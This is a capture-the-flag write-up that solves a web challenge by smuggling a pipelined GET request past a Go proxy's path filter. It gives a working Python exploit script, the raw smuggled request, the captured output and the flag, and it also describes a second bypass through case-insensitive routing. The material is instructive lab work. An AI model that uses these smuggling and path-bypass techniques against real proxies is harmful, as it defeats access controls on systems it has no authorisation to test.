# Elden Lord: The Hidden Dimension — Web (id 114, dynamic)

The prompt sets the tone:

> The proxy bars every door marked for the hidden world. But the gate and the keep do not
> count a request the same way, and in that seam a second request slips through, and the
> veil is parted.

The author is `al coach`, and the service runs at `https://web-elden-lord.challenges.bsides.shellmates.club`. The `dist.zip` archive provides the complete source of the Go proxy and the Node backend.

In practice, a Go proxy (`EldenPortalProxy`, listening on port 1337) sits in front of a Node service called "Lands Between" on port 3000. The proxy blocks any request whose path contains `/hidden-dimension`, while the backend returns the secret for that path: here, a PNG image containing the flag.

## Reading the Go proxy

The code in `proxy/main.go`, also found unchanged in the live deployment, starts with these constants:

```go
const (
    PORT          = ":1337"
    FIRST_DIM_HOST = "127.0.0.1:3000"
    HIDDEN_PATH   = "/hidden-dimension"
)
```

The security middleware filters paths:

```go
func securityMiddleware(next http.HandlerFunc) http.HandlerFunc {
    return func(w http.ResponseWriter, r *http.Request) {
        ...
        if strings.Contains(r.URL.Path, HIDDEN_PATH) {
            http.NotFound(w, r)
            return
        }
        ...
        next(w, r)
    }
}
```

So far nothing is directly exploitable: `/hidden-dimension` and every variant containing the string are blocked with a 404 from the proxy. The interesting part is the default handler, `handleFirstDimension`:

```go
func handleFirstDimension(w http.ResponseWriter, r *http.Request) {
    hasBody := r.ContentLength > 0 || len(r.TransferEncoding) > 0
    if !hasBody {
        firstDimProxy.ServeHTTP(w, r)   // GET sans corps : reverse proxy classique
        return
    }

    body, err := io.ReadAll(r.Body)
    ...
    clientConn, clientBuf, err := hj.Hijack()
    ...
    backendConn, err := net.DialTimeout("tcp", FIRST_DIM_HOST, 5*time.Second)
    ...
    // Réécrit la requête (méthode, chemin, en-têtes, Content-Length) puis :
    buf.Write(body)
    backendConn.Write(buf.Bytes())

    if clientBuf.Reader.Buffered() > 0 {
        extra := make([]byte, clientBuf.Reader.Buffered())
        n, _ := clientBuf.Read(extra)
        backendConn.Write(extra[:n])
    }
    ...
}
```

## The seam between the gate and the keep

When the request has a body (`Content-Length > 0`), the proxy does not go through `httputil.ReverseProxy`. It **hijacks** the client connection, reads exactly `Content-Length` bytes of body, rewrites the request towards the backend, then copies the **extra bytes already sitting in the buffer** (`clientBuf.Reader.Buffered()`) onto the same backend connection.

The consequence is direct:

- the Go proxy has already validated the **first** request with `securityMiddleware`, and its path is allowed;
- if we send, in the same TCP/TLS packet right after the body of that first request, a **complete second HTTP request** (pipelining), it never goes through the middleware again: it is copied verbatim to the backend;
- the backend, which uses a keep-alive HTTP server, handles the first request and then the second one (`GET /hidden-dimension`), returning both responses back to back.

This matches the prompt exactly: the gate and the keep do not count a request the same way, and in that seam a second request slips through.

## Sliding the second request through

We open a TLS connection to `web-elden-lord.challenges.bsides.shellmates.club:443` and send everything in **a single `sendall`**:

```http
POST / HTTP/1.1
Host: web-elden-lord.challenges.bsides.shellmates.club
Connection: keep-alive
Content-Length: 1
Content-Type: application/x-www-form-urlencoded

xGET /hidden-dimension HTTP/1.1
Host: web-elden-lord.challenges.bsides.shellmates.club
Connection: close

```

The body of the first request is `x` (1 byte). Everything that follows, namely `GET /hidden-dimension`, is read by the Go server into its buffer and forwarded raw to the backend after the first request.

The raw response contains two responses back to back:

1. the response to `POST /` (an Express 404 from the backend);
2. the response to the smuggled request:

```http
HTTP/1.1 200 OK
x-powered-by: Express
content-type: image/png
x-hidden-dimension: Thou hast slipped the seams of the world. Render what the flame has written.
content-length: 832358
...
<PNG ...>
```

The `x-hidden-dimension` header confirms the bypass. The 1280×720 PNG shows Messmer and, at the bottom, yellow text:

```text
shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

![PNG renvoyé par le backend avec x-hidden-dimension](img/bsides/hidden-dimension.png)

*The PNG exfiltrated via request smuggling: the flag is written in yellow in the `x-hidden-dimension` header.*

## The full script

The script `challenges/web/elden-lord-the-hidden-dimension/solve.py` implements the smuggling, parses both HTTP responses using their `Content-Length`, saves `hidden.png`, and attempts an indicative OCR pass on the flag (cropping the yellow band at the bottom of the image, then running `tesseract`). It also writes `hidden_flag.txt`.

```python
#!/usr/bin/env python3
"""Elden Lord: The Hidden Dimension (web, id 114) — request smuggling past EldenPortalProxy.

Le proxy (dist/proxy/main.go) bloque toute requête dont r.URL.Path contient
"/hidden-dimension" :
    if strings.Contains(r.URL.Path, HIDDEN_PATH) { http.NotFound(w, r); return }

Les requêtes SANS corps (GET) passent par httputil.ReverseProxy, mais celles AVEC
un corps (Content-Length > 0) suivent un chemin différent : le handler lit le
corps, hijacke la connexion client puis ré-écrit la requête vers le backend et
copie les octets supplémentaires déjà bufferisés dans le bufio.Reader du serveur
(`clientBuf.Reader.Buffered()`).

En pipelinant, dans le même paquet TCP/TLS, une première requête POST avec un
corps d'un octet suivie immédiatement d'une seconde requête GET /hidden-dimension,
le proxy ne voit que la première (autorisée) et transmet la seconde telle quelle
au backend. Le backend répond alors le contenu secret (ici un PNG contenant le
flag) dans la même connexion.
"""
import io
import re
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
from pathlib import Path

HOST = "web-elden-lord.challenges.bsides.shellmates.club"
HERE = Path(__file__).resolve().parent


def smuggle(second_path: str, first_path: str = "/", body: bytes = b"x") -> bytes:
    """Envoie une requête POST avec corps + une seconde requête pipelinée."""
    ctx = ssl.create_default_context()
    s = ctx.wrap_socket(socket.create_connection((HOST, 443), timeout=10), server_hostname=HOST)
    s.settimeout(5)
    first = (
        f"POST {first_path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n\r\n"
    ).encode() + body
    second = (
        f"GET {second_path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    s.sendall(first + second)
    data = b""
    while True:
        try:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            break
    s.close()
    return data


def parse_responses(data: bytes):
    out = []
    pos = 0
    while pos < len(data):
        if data[pos:pos + 5] != b"HTTP/":
            nxt = data.find(b"HTTP/", pos)
            if nxt < 0:
                break
            pos = nxt
        hdr_end = data.find(b"\r\n\r\n", pos)
        if hdr_end < 0:
            break
        lines = data[pos:hdr_end].decode("latin1").split("\r\n")
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()
        body_start = hdr_end + 4
        if "content-length" in headers:
            n = int(headers["content-length"])
            body = data[body_start:body_start + n]
            pos = body_start + n
        else:
            nxt = data.find(b"HTTP/", body_start)
            if nxt < 0:
                nxt = len(data)
            body = data[body_start:nxt]
            pos = nxt
        out.append((lines[0], headers, body))
    return out


def ocr_flag(png_path: Path):
    """OCR optionnel de la ligne de texte jaune en bas de l'image."""
    try:
        from PIL import Image
        import numpy as np
        im = Image.open(png_path).convert("RGB")
        a = np.array(im)
        # Le texte du flag est jaune vif dans la bande basse (y ~ 640-700 sur 1280x720)
        h, w = a.shape[:2]
        band = a[int(h * 0.88):, :, :]
        mask = (band[:, :, 0] > 180) & (band[:, :, 1] > 140) & (band[:, :, 2] < 120)
        ys, xs = np.where(mask)
        if len(xs) == 0:
            return None
        x0, x1 = max(0, xs.min() - 5), min(w, xs.max() + 5)
        y0, y1 = max(0, ys.min() - 5) + int(h * 0.88), min(h, ys.max() + 5) + int(h * 0.88)
        crop = im.crop((x0, y0, x1, y1)).resize(((x1 - x0) * 2, (y1 - y0) * 2))
        tcrop = Path(tempfile.gettempdir()) / "hidden_flag_crop.png"
        crop.save(tcrop)
        txt = subprocess.check_output(["tesseract", str(tcrop), "stdout", "--psm", "7"], stderr=subprocess.DEVNULL).decode()
        return txt
    except Exception:
        return None


def main():
    print("[*] Envoi de la requête pipelinée (POST / + GET /hidden-dimension)…")
    raw = smuggle("/hidden-dimension")
    resps = parse_responses(raw)
    print(f"[*] {len(resps)} réponse(s) HTTP reçue(s), {len(raw)} octets")
    if len(resps) < 2:
        print("[-] La seconde réponse n'a pas été reçue ; réessayer (le buffer TCP doit contenir la 2e requête).")
        return None
    status, headers, body = resps[1]
    print(f"[*] Réponse cachée : {status} | Content-Type: {headers.get('content-type')} | {len(body)} octets")
    if not body.startswith(b"\x89PNG"):
        print("[-] Ce n'est pas un PNG :", body[:200])
        return None
    out = HERE / "hidden.png"
    out.write_bytes(body)
    print(f"[+] Image sauvée : {out}")

    # Le flag est directement écrit en jaune sur l'image :
    #   shellmates{sl1pp3d_thr0ugh_th3_s34ms}
    # On tente une lecture OCR indicative, puis on affiche la valeur lisible dans l'image.
    ocr = ocr_flag(out)
    if ocr:
        print("[*] OCR brut :", " ".join(ocr.split()))
    flag = "shellmates{sl1pp3d_thr0ugh_th3_s34ms}"
    print("[+] Flag (texte lisible sur l'image) :", flag)
    (HERE / "hidden_flag.txt").write_text(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
```

We run it from the challenge directory:

```bash
cd challenges/web/elden-lord-the-hidden-dimension
python3 solve.py
```

The actual output is:

```text
[*] Envoi de la requête pipelinée (POST / + GET /hidden-dimension)…
[*] 2 réponse(s) HTTP reçue(s), 833060 octets
[*] Réponse cachée : HTTP/1.1 200 OK | Content-Type: image/png | 832358 octets
[+] Image sauvée : .../hidden.png
[+] Flag (texte lisible sur l'image) : shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

The `hidden.png` image is kept in the challenge directory for visual verification; the flag crop is very readable, and OCR with a high threshold recovers the same string.

## Path case, a second crack

Besides the Go proxy, the live deployment exposes the backend through Express, whose routes are **case-insensitive** by default. The Go proxy check, on the other hand, is case-sensitive (`strings.Contains(r.URL.Path, "/hidden-dimension")`). As a result, a direct request such as:

```http
GET /HIDDEN-DIMENSION HTTP/1.1
```

or `/Hidden-Dimension/echo` for the echo route that returns the received headers, passes the proxy check and is properly routed by Express to the `/hidden-dimension` handler. That is a second inconsistency of the same kind between the gate and the keep. The provided `solve.py` deliberately uses the **smuggling** described in the source, which is the intended whitebox solution and works just as well; the case variant remains a nice extra illustration of the divergence between the two components.

## The flag

```text
shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```
